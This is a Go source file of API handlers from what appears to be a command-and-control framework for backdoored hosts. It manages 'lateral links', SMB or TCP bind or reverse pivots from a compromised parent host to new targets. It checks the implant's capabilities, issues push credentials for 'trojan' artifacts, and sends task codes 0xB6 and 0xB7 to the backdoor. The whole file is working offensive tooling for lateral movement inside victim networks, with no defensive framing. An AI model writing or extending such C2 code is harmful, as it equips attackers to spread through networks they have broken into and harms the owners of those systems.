package api

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"strings"
	"time"

	"github.com/gin-gonic/gin"
	"google.golang.org/grpc/codes"
	grpcstatus "google.golang.org/grpc/status"

	"xuantong/pkg/model"
	pb "xuantong/sdk/proto"
)

// lateralLinkView 是横向链路的控制台视图（不含任何密钥）。
type lateralLinkView struct {
	Worker       string `json:"worker"`
	LinkID       string `json:"link_id"`
	ParentHostID string `json:"parent_host_id"`
	ChildHostID  string `json:"child_host_id"`
	Transport    string `json:"transport"`
	Direction    string `json:"direction"`
	ParentAddr   string `json:"parent_addr"`
	LeafAddr     string `json:"leaf_addr"`
	Technique    string `json:"technique"`
	State        string `json:"state"`
	Depth        int32  `json:"depth"`
	Remark       string `json:"remark"`
	LastError    string `json:"last_error"`
	CreatedAt    int64  `json:"created_at"`
	UpdatedAt    int64  `json:"updated_at"`
	ObjectKey    string `json:"object_key"`
	Filename     string `json:"filename"`
	Sha256       string `json:"sha256"`
	SizeBytes    int64  `json:"size_bytes"`
}

func lateralView(worker string, m *pb.LateralLinkMsg) lateralLinkView {
	return lateralLinkView{
		Worker: worker, LinkID: m.GetLinkId(), ParentHostID: m.GetParentHostId(),
		ChildHostID: m.GetChildHostId(), Transport: m.GetTransport(), Direction: m.GetDirection(),
		ParentAddr: m.GetParentAddr(), LeafAddr: m.GetLeafAddr(), Technique: m.GetTechnique(),
		State: m.GetState(), Depth: m.GetDepth(), Remark: m.GetRemark(), LastError: m.GetLastError(),
		CreatedAt: m.GetCreatedAt(), UpdatedAt: m.GetUpdatedAt(), ObjectKey: m.GetObjectKey(),
		Filename: m.GetFilename(), Sha256: m.GetSha256(), SizeBytes: m.GetSizeBytes(),
	}
}

func randomLinkID() string {
	b := make([]byte, 16)
	if _, err := rand.Read(b); err != nil {
		return ""
	}
	return hex.EncodeToString(b)
}

// LateralList 聚合各 listener 节点的横向链路。
func (h *Handler) LateralList(c *gin.Context) {
	var params struct {
		Worker       string `json:"worker"`
		ParentHostID string `json:"parent_host_id"`
		State        string `json:"state"`
	}
	_ = c.ShouldBindJSON(&params)
	workers, err := model.ListWorkers("listener")
	if err != nil {
		c.JSON(200, gin.H{"code": 500, "message": "读取节点台账失败：" + err.Error(), "data": []lateralLinkView{}})
		return
	}
	if w := strings.TrimSpace(params.Worker); w != "" {
		filtered := workers[:0]
		for _, it := range workers {
			if it.Name == w {
				filtered = append(filtered, it)
			}
		}
		workers = filtered
	}
	out := make([]lateralLinkView, 0)
	for _, w := range workers {
		name := w.Name
		var rsp *pb.LateralLinkList
		ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
		err := h.Registry.CallListenerOptional(ctx, name, func(client pb.ListenerWorkerServiceClient) error {
			var callErr error
			rsp, callErr = client.ListLateralLinks(ctx, &pb.ListLateralLinksReq{
				ParentHostId: params.ParentHostID, State: params.State,
			})
			return callErr
		})
		cancel()
		if err != nil || rsp == nil {
			continue
		}
		for _, m := range rsp.GetLinks() {
			out = append(out, lateralView(name, m))
		}
	}
	c.JSON(200, gin.H{"code": 200, "message": "获取数据成功！", "data": out})
}

// LateralCreate 创建一条横向链路。
//
// 第一里程碑不编译叶子载荷：worker 返回空 object_key 与提示，操作员使用
// 自行投递的横向载荷建链。父级在线/能力/平台由 master 预检，worker 复核。
func (h *Handler) LateralCreate(c *gin.Context) {
	if !h.requirePerm(c, PermHostDanger) {
		return
	}
	var params struct {
		ParentHostID string `json:"parent_host_id"`
		Transport    string `json:"transport"`
		Direction    string `json:"direction"`
		TargetHost   string `json:"target_host"`
		PipeName     string `json:"pipe_name"`
		Port         int32  `json:"port"`
		OS           string `json:"os"`
		Arch         string `json:"arch"`
		Fileworker   string `json:"fileworker"`
		Remark       string `json:"remark"`
	}
	_ = c.ShouldBindJSON(&params)
	parent := strings.TrimSpace(params.ParentHostID)
	transport := strings.ToLower(strings.TrimSpace(params.Transport))
	direction := strings.ToLower(strings.TrimSpace(params.Direction))
	target := strings.TrimSpace(params.TargetHost)
	switch {
	case parent == "":
		failJSON(c, 400, "请选择父级主机！")
		return
	case transport != "smb" && transport != "tcp":
		failJSON(c, 400, "传输必须是 smb 或 tcp")
		return
	case direction != "bind" && direction != "reverse":
		failJSON(c, 400, "方向必须是 bind 或 reverse")
		return
	case target == "" || strings.ContainsAny(target, "| \t\r\n"):
		failJSON(c, 400, "目标主机非法")
		return
	}
	operator := h.currentUser(c)
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Minute)
	defer cancel()

	node, err := h.Registry.Locate(ctx, parent)
	if err != nil || node == "" {
		msg := "无法解析父级所属监听器节点"
		if err != nil {
			msg += "：" + err.Error()
		}
		failJSON(c, 400, msg)
		return
	}
	var info *pb.HostInfoMsg
	if err := h.Registry.CallListener(ctx, node, func(client pb.ListenerWorkerServiceClient) error {
		var callErr error
		info, callErr = client.GetHostInfo(ctx, &pb.HostIdReq{HostId: parent})
		return callErr
	}); err != nil || info == nil {
		failJSON(c, 400, "父级主机不可用")
		return
	}
	if !info.GetOnline() {
		failJSON(c, 400, "父级主机不在线")
		return
	}
	if !strings.Contains(info.GetCaps(), "lateral_parent_v1") {
		failJSON(c, 400, "父级未声明 lateral_parent_v1，需重新编译部署后门")
		return
	}
	if transport == "smb" && !strings.EqualFold(info.GetOsType(), "windows") {
		failJSON(c, 400, "SMB 只支持 Windows 父级")
		return
	}
	if params.OS == "" {
		params.OS = info.GetOsType()
	}
	if params.Arch == "" {
		params.Arch = info.GetCpu()
	}
	fw, err := h.Registry.ResolveFile(strings.TrimSpace(params.Fileworker))
	if err != nil {
		failJSON(c, 400, "请选择在线的文件管理节点："+err.Error())
		return
	}
	pushGrants, err := h.mintArtifactPushGrants(fw, "trojan")
	if err != nil {
		failJSON(c, 500, "申请产物推送凭据失败："+err.Error())
		return
	}
	linkID := randomLinkID()
	if linkID == "" {
		failJSON(c, 500, "生成 link_id 失败")
		return
	}
	req := &pb.CreateLateralLinkReq{
		ParentHostId: parent, LinkId: linkID, Transport: transport, Direction: direction,
		TargetHost: target, PipeName: params.PipeName, Port: params.Port,
		Os: params.OS, Arch: params.Arch, Technique: "manual", Operator: operator, Remark: params.Remark,
		Fileworker: fw.Name, FileRpcAddr: fw.Addr, FileMetaJson: fw.MetaJSON, PushGrants: pushGrants,
	}
	var rsp *pb.CreateLateralLinkRsp
	err = h.Registry.CallListenerOptional(ctx, node, func(client pb.ListenerWorkerServiceClient) error {
		var callErr error
		rsp, callErr = client.CreateLateralLink(ctx, req)
		return callErr
	})
	if grpcstatus.Code(err) == codes.Unimplemented {
		failJSON(c, 400, "监听器节点未升级，不支持横向链路")
		return
	}
	if err != nil {
		h.audit(c, model.AuditActionLateralCreate, "host", parent, target, "创建横向链路失败："+err.Error(), false, err.Error())
		failJSON(c, 500, err.Error())
		return
	}
	if rsp == nil || !rsp.GetOk() {
		msg := "创建横向链路失败"
		if rsp != nil && rsp.GetMessage() != "" {
			msg = rsp.GetMessage()
		}
		h.audit(c, model.AuditActionLateralCreate, "host", parent, target, msg, false, msg)
		failJSON(c, 400, msg)
		return
	}
	h.audit(c, model.AuditActionLateralCreate, "host", parent, target,
		"创建横向链路 "+rsp.GetLinkId()+"（"+transport+"/"+direction+"）", true, "")
	c.JSON(200, gin.H{"code": 200, "message": rsp.GetMessage(), "data": gin.H{
		"link_id": rsp.GetLinkId(), "parent_addr": rsp.GetParentAddr(), "leaf_addr": rsp.GetLeafAddr(),
		"transport": rsp.GetTransport(), "direction": rsp.GetDirection(), "state": rsp.GetState(),
		"object_key": rsp.GetObjectKey(), "filename": rsp.GetFilename(), "sha256": rsp.GetSha256(),
		"size_bytes": rsp.GetSizeBytes(),
	}})
}

// LateralStart 取 0xB6 内容并下发给父级。
func (h *Handler) LateralStart(c *gin.Context) {
	if !h.requirePerm(c, PermHostDanger) {
		return
	}
	var params struct {
		LinkID       string `json:"link_id"`
		ParentHostID string `json:"parent_host_id"`
		Worker       string `json:"worker"`
	}
	_ = c.ShouldBindJSON(&params)
	linkID := strings.TrimSpace(params.LinkID)
	if linkID == "" {
		failJSON(c, 400, "缺少 link_id")
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	node := strings.TrimSpace(params.Worker)
	if node == "" {
		var err error
		node, err = h.Registry.Locate(ctx, params.ParentHostID)
		if err != nil || node == "" {
			failJSON(c, 400, "无法解析父级所属监听器节点")
			return
		}
	}
	var rsp *pb.LateralTaskRsp
	err := h.Registry.CallListenerOptional(ctx, node, func(client pb.ListenerWorkerServiceClient) error {
		var callErr error
		rsp, callErr = client.GetLateralTask(ctx, &pb.LateralLinkReq{LinkId: linkID})
		return callErr
	})
	if grpcstatus.Code(err) == codes.Unimplemented {
		failJSON(c, 400, "监听器节点未升级，不支持横向链路")
		return
	}
	if err != nil || rsp == nil || !rsp.GetOk() {
		msg := "取链路任务失败"
		if err != nil {
			msg += "：" + err.Error()
		} else if rsp != nil && rsp.GetMessage() != "" {
			msg = rsp.GetMessage()
		}
		failJSON(c, 400, msg)
		return
	}
	ok, msg, _ := h.sendTaskEx(params.ParentHostID, "0xB6", rsp.GetContent(), h.currentUser(c))
	if !ok {
		h.audit(c, model.AuditActionLateralStart, "host", params.ParentHostID, linkID, "下发横向链路失败："+msg, false, msg)
		failJSON(c, 400, msg)
		return
	}
	h.audit(c, model.AuditActionLateralStart, "host", params.ParentHostID, linkID, "下发横向链路任务", true, "")
	okJSON(c, "链路任务已下发")
}

// LateralClose 撤销链路并尽力下发 0xB7。
func (h *Handler) LateralClose(c *gin.Context) {
	if !h.requirePerm(c, PermHostDanger) {
		return
	}
	var params struct {
		LinkID       string `json:"link_id"`
		ParentHostID string `json:"parent_host_id"`
		Worker       string `json:"worker"`
	}
	_ = c.ShouldBindJSON(&params)
	linkID := strings.TrimSpace(params.LinkID)
	if linkID == "" {
		failJSON(c, 400, "缺少 link_id")
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	node := strings.TrimSpace(params.Worker)
	if node == "" {
		var err error
		node, err = h.Registry.Locate(ctx, params.ParentHostID)
		if err != nil || node == "" {
			failJSON(c, 400, "无法解析父级所属监听器节点")
			return
		}
	}
	var ack *pb.Ack
	err := h.Registry.CallListenerOptional(ctx, node, func(client pb.ListenerWorkerServiceClient) error {
		var callErr error
		ack, callErr = client.RevokeLateralLink(ctx, &pb.LateralLinkReq{LinkId: linkID, Operator: h.currentUser(c)})
		return callErr
	})
	if grpcstatus.Code(err) == codes.Unimplemented {
		failJSON(c, 400, "监听器节点未升级，不支持横向链路")
		return
	}
	if err != nil || ack == nil || !ack.GetOk() {
		msg := "撤销链路失败"
		if err != nil {
			msg += "：" + err.Error()
		} else if ack != nil && ack.GetMessage() != "" {
			msg = ack.GetMessage()
		}
		failJSON(c, 400, msg)
		return
	}
	// 尽心下发 0xB7；父级离线不影响撤销结果。
	_, _, _ = h.sendTaskEx(params.ParentHostID, "0xB7", linkID, h.currentUser(c))
	h.audit(c, model.AuditActionLateralClose, "host", params.ParentHostID, linkID, "撤销横向链路", true, "")
	okJSON(c, "链路已撤销")
}

// LateralRemove 删除已关闭/过期链路。
func (h *Handler) LateralRemove(c *gin.Context) {
	if !h.requirePerm(c, PermHostDanger) {
		return
	}
	var params struct {
		LinkID       string `json:"link_id"`
		ParentHostID string `json:"parent_host_id"`
		Worker       string `json:"worker"`
	}
	_ = c.ShouldBindJSON(&params)
	linkID := strings.TrimSpace(params.LinkID)
	if linkID == "" {
		failJSON(c, 400, "缺少 link_id")
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	node := strings.TrimSpace(params.Worker)
	if node == "" {
		var err error
		node, err = h.Registry.Locate(ctx, params.ParentHostID)
		if err != nil || node == "" {
			failJSON(c, 400, "无法解析父级所属监听器节点")
			return
		}
	}
	var ack *pb.Ack
	err := h.Registry.CallListenerOptional(ctx, node, func(client pb.ListenerWorkerServiceClient) error {
		var callErr error
		ack, callErr = client.RevokeLateralLink(ctx, &pb.LateralLinkReq{LinkId: linkID, Operator: h.currentUser(c), Purge: true})
		return callErr
	})
	if err != nil || ack == nil || !ack.GetOk() {
		msg := "删除链路失败"
		if err != nil {
			msg += "：" + err.Error()
		} else if ack != nil && ack.GetMessage() != "" {
			msg = ack.GetMessage()
		}
		failJSON(c, 400, msg)
		return
	}
	h.audit(c, model.AuditActionLateralRemove, "host", params.ParentHostID, linkID, "删除横向链路", true, "")
	okJSON(c, "链路记录已删除")
}
